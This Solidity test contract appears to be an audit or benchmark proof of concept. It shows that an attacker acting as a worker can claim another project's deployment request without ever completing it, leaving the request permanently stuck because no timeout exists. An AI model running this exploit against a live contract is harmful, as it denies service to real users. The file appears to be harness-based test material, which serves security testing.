// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L00_r1 is ExhibitHarness {
    function _createDeploymentRequestAs(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0x1111);
        address attacker = address(0x2222);
        address worker2 = address(0x3333);
        address worker3 = address(0x4444);

        // Baseline: a legitimate worker can pick up a fresh public deployment request.
        bytes32 pidA = bytes32(uint256(1));
        bytes32 reqA = _createDeploymentRequestAs(victim, pidA);
        vm.warp(block.timestamp + 1 days);

        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidA, reqA
        );
        vm.prank(worker2);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);

        // Attack: malicious worker picks up project B's request and never submits proof.
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqB = _createDeploymentRequestAs(victim, pidB);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // No timeout/cancellation exists; even after time passes the slot stays stuck.
        vm.warp(block.timestamp + 1 days);

        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidB, reqB
        );
        vm.prank(worker3);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);

        assertTrue(okBefore, "baseline legitimate pickup failed");
        assertFalse(okAfter, "fresh worker pickup succeeded despite stuck Pickup request");
    }
}
